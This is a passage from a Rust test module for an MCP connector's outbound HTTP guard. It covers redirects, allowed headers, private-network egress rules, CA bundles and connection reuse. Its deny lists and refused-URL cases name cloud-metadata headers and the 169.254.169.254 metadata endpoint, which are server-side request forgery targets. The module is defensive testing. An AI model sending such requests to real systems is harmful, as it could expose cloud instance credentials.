                            "HTTP/1.1 302 Found\r\nLocation: http://localhost:{}/mcp/\r\nContent-Length: 0\r\n\r\n",
                            addr.port()
                        )
                    };
                    let _ = sock.write_all(reply.as_bytes()).await;
                });
            }
        });
        let client = trusted_http_client();

        let followed = client
            .get(format!("http://{addr}/mcp"))
            .send()
            .await
            .unwrap();
        assert_eq!(followed.text().await.unwrap(), "ok");

        // Same port, other host: `127.0.0.1` to `localhost` is another origin.
        let err = client
            .get(format!("http://{addr}/elsewhere"))
            .send()
            .await
            .expect_err("a redirect to another origin must not be followed");
        assert!(err.is_redirect(), "{err}");
    }

    #[test]
    fn connector_headers_that_reach_infrastructure_are_refused() {
        for name in [
            "Metadata-Flavor",
            "metadata-flavor",
            " Metadata-Flavor ",
            "X-Google-Metadata-Request",
            "Metadata",
            "X-aws-ec2-metadata-token",
            "Host",
            "X-Forwarded-For",
            "X-Forwarded-Host",
            "Forwarded",
            "Proxy-Authorization",
            "Transfer-Encoding",
        ] {
            assert!(!connector_header_allowed(name), "{name}");
        }
        for name in [
            "Authorization",
            "X-Api-Key",
            "Notion-Version",
            "Accept-Language",
        ] {
            assert!(connector_header_allowed(name), "{name}");
        }
        assert!(validate_connector_headers(["X-Api-Key", "Authorization"]).is_ok());
        assert!(matches!(
            validate_connector_headers(["X-Api-Key", "Metadata-Flavor"]),
            Err(McpError::BadRequest(_))
        ));
    }

    fn opened(networks: &str) -> EgressPolicy {
        EgressPolicy::new(
            nasiko_config::parse_private_networks(Some(networks)).unwrap(),
            [],
        )
    }

    // IP literals resolve without DNS, so these stay hermetic.
    #[tokio::test]
    async fn a_connector_url_is_public_private_or_refused() {
        let policy = opened("10.20.0.0/16:8000");
        let classify = |url: &'static str| {
            let policy = policy.clone();
            async move { classify_connector_url(&policy, url).await }
        };
        assert_eq!(
            classify("https://93.184.216.34/mcp").await.unwrap(),
            UrlNetwork::Public
        );
        assert_eq!(
            classify("http://10.20.1.5:8000/mcp").await.unwrap(),
            UrlNetwork::Private
        );
        assert_eq!(
            classify("http://[::ffff:10.20.1.5]:8000/mcp")
                .await
                .unwrap(),
            UrlNetwork::Private
        );
        for refused in [
            "http://10.20.1.5:8001/mcp",
            "http://10.20.1.5/mcp",
            "http://10.21.0.1:8000/mcp",
            "http://169.254.169.254:8000/latest/meta-data/",
            "http://127.0.0.1:8000/mcp",
            "http://localhost:8000/mcp",
            "ftp://10.20.1.5:8000/mcp",
            "not a url",
        ] {
            assert!(
                matches!(classify(refused).await, Err(McpError::BadRequest(_))),
                "{refused} must be refused"
            );
        }
    }

    #[tokio::test]
    async fn with_nothing_opened_a_private_url_is_refused_as_before() {
        let public_only = EgressPolicy::default();
        let err = classify_connector_url(&public_only, "http://10.20.1.5:8000/mcp")
            .await
            .unwrap_err();
        assert!(
            err.to_string()
                .contains("url resolves to a disallowed (private/internal) address"),
            "{err}"
        );
    }

    #[test]
    fn a_saved_private_url_is_rechecked_against_the_current_policy() {
        let policy = opened("10.0.0.0/24:8000");
        // Still opened: the entry's address and port, and a hostname on that port.
        assert!(private_url_still_open(&policy, "http://10.0.0.5:8000/mcp"));
        assert!(private_url_still_open(
            &policy,
            "http://mcp.corp.internal:8000/mcp"
        ));
        // A public address stays reachable, as it would be for any connector.
        assert!(private_url_still_open(
            &policy,
            "http://93.184.216.34:8000/mcp"
        ));
        // The port was closed, explicitly or by the scheme's default.
        assert!(!private_url_still_open(&policy, "http://10.0.0.5:9000/mcp"));
        assert!(!private_url_still_open(
            &policy,
            "https://mcp.corp.internal/mcp"
        ));
        // An IP literal outside every opened range is never resolved, so only this catches it.
        assert!(!private_url_still_open(&policy, "http://10.9.9.9:8000/mcp"));
        assert!(!private_url_still_open(
            &policy,
            "http://169.254.169.254:8000/"
        ));
        assert!(!private_url_still_open(&policy, "not a url"));
    }

    async fn one_answer_server(reply: &'static str) -> SocketAddr {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((mut sock, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut buf = [0u8; 4096];
                    let _ = sock.read(&mut buf).await;
                    let _ = sock.write_all(reply.as_bytes()).await;
                });
            }
        });
        addr
    }

    #[tokio::test]
    async fn the_private_client_reaches_an_opened_range_and_nothing_else() {
        let addr = one_answer_server("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok").await;
        // A hostname, so the request goes through the resolver.
        let url = format!("http://localhost:{}/mcp", addr.port());

        let opened = EgressPolicy::opening_loopback_for_tests(vec![PrivateNetwork {
            range: nasiko_config::private_networks::IpRange::parse("127.0.0.1").unwrap(),
            port: addr.port(),
        }]);
        let reached = private_http_client(Arc::new(opened), &[])
            .get(&url)
            .send()
            .await
            .unwrap();
        assert_eq!(reached.text().await.unwrap(), "ok");

        let closed = private_http_client(Arc::new(EgressPolicy::default()), &[])
            .get(&url)
            .send()
            .await;
        assert!(closed.is_err(), "a range nobody opened must not resolve");
    }

    #[tokio::test]
    async fn the_private_client_follows_no_redirect_off_its_origin() {
        let addr = one_answer_server(
            "HTTP/1.1 302 Found\r\nLocation: http://10.0.0.9:8000/mcp\r\nContent-Length: 0\r\n\r\n",
        )
        .await;
        let opened = EgressPolicy::opening_loopback_for_tests(vec![PrivateNetwork {
            range: nasiko_config::private_networks::IpRange::parse("127.0.0.1").unwrap(),
            port: addr.port(),
        }]);
        let err = private_http_client(Arc::new(opened), &[])
            .get(format!("http://localhost:{}/mcp", addr.port()))
            .send()
            .await
            .expect_err("a redirect to another origin must not be followed");
        assert!(err.is_redirect(), "{err}");
    }

    const TEST_CA: &str = "-----BEGIN CERTIFICATE-----
MIIBcDCCARagAwIBAgIUHWQ/F0ignZ7BwS5sD9w3pyjLomgwCgYIKoZIzj0EAwIw
HTEbMBkGA1UEAwwSbmFzaWtvLW1jcC10ZXN0LWNhMCAXDTI2MTIwOTExMDc1MVoY
DzIxMjYxMTE1MTEwNzUxWjAdMRswGQYDVQQDDBJuYXNpa28tbWNwLXRlc3QtY2Ew
WTATBgcqhkjOPQIBBggqhkjOPQMBBwNCAAQ7nbfSJ1DrK4sY+ISzD/FamqrNqggI
ZchJIj5K+a8lk5kHj+SQok48bSmHsT0YS+2ulMqItJK2FeYOewUY1c3UozIwMDAd
BgNVHQ4EFgQUsJ2bPo68O9DG/hiDQ/a9B6y+dY8wDwYDVR0TAQH/BAUwAwEB/zAK
BggqhkjOPQQDAgNIADBFAiEAsvozZ7PavdyTRN5mLeL1d2OUbJ+ZIZQgd6yJNUcN
UFgCIA6Xaf++ltDpovvIfY/hI7Mg9r1tLUy1njpvYBux7Xje
-----END CERTIFICATE-----
";

    #[test]
    fn the_extra_ca_bundle_must_hold_a_certificate() {
        let dir = tempfile::tempdir().unwrap();
        let write = |name: &str, body: &str| {
            let path = dir.path().join(name);
            std::fs::write(&path, body).unwrap();
            path.to_string_lossy().into_owned()
        };
        let bundle = write("ca.pem", &format!("{TEST_CA}{TEST_CA}"));
        assert_eq!(load_extra_roots(&bundle).unwrap().len(), 2);

        let empty = write("empty.pem", "");
        assert!(
            load_extra_roots(&empty)
                .unwrap_err()
                .contains("no PEM certificate")
        );
        let missing = dir.path().join("missing.pem");
        assert!(
            load_extra_roots(&missing.to_string_lossy())
                .unwrap_err()
                .contains("cannot read")
        );
        // A certificate is accepted by the client builder too.
        let roots = load_extra_roots(&bundle).unwrap();
        private_http_client(Arc::new(EgressPolicy::default()), &roots);
    }

    #[tokio::test]
    async fn no_reuse_client_opens_a_new_connection_per_request() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let accepted = Arc::new(AtomicUsize::new(0));
        let counter = accepted.clone();
        // Answers every request on a kept-alive connection, as APIM does.
        tokio::spawn(async move {
            loop {
                let (mut sock, _) = listener.accept().await.unwrap();
                counter.fetch_add(1, Ordering::SeqCst);
                tokio::spawn(async move {
                    let mut buf = [0u8; 4096];
                    while sock.read(&mut buf).await.is_ok_and(|n| n > 0) {
                        let reply = "HTTP/1.1 400 Bad Request\r\nContent-Length: 7\r\n\r\nsession";
                        if sock.write_all(reply.as_bytes()).await.is_err() {
                            break;
                        }
                    }
                });
            }
        });

        let client = guarded_http_client_no_reuse();
        for _ in 0..2 {
            let resp = client
                .post(format!("http://{addr}/mcp"))
                .json(&serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}))
                .send()
                .await
                .unwrap();
            assert_eq!(resp.text().await.unwrap(), "session");
        }
        assert_eq!(accepted.load(Ordering::SeqCst), 2);
    }
}
